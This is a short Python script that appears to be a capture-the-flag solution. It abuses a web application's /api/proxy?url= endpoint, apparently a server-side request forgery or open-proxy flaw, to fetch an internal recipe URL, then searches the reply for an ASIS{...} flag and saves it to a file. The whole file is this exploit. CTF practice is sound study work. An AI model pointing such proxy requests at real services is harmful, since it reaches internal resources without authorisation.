#!/usr/bin/env python3
import argparse
import re
import sys
from urllib.parse import quote
import requests

FLAG_RE = re.compile(r"ASIS\{[^}]+\}")


def solve(base):
    urls = ["https://img.proxydough.net/api/recipe"]
    for asset in urls:
        target = base.rstrip('/') + "/api/proxy?url=" + quote(asset, safe="")
        try:
            r = requests.get(target, timeout=15)
        except requests.RequestException as e:
            print(e)
            continue
        print(target, r.status_code)
        m = FLAG_RE.search(r.text)
        if m:
            with open('flag.txt', 'w') as f:
                f.write(m.group(0) + '\n')
            print(m.group(0))
            return m.group(0)
    return None

if __name__ == '__main__':
    p = argparse.ArgumentParser()
    p.add_argument('--url', default='https://proxydough.net')
    args = p.parse_args()
    if not solve(args.url):
        sys.exit(1)
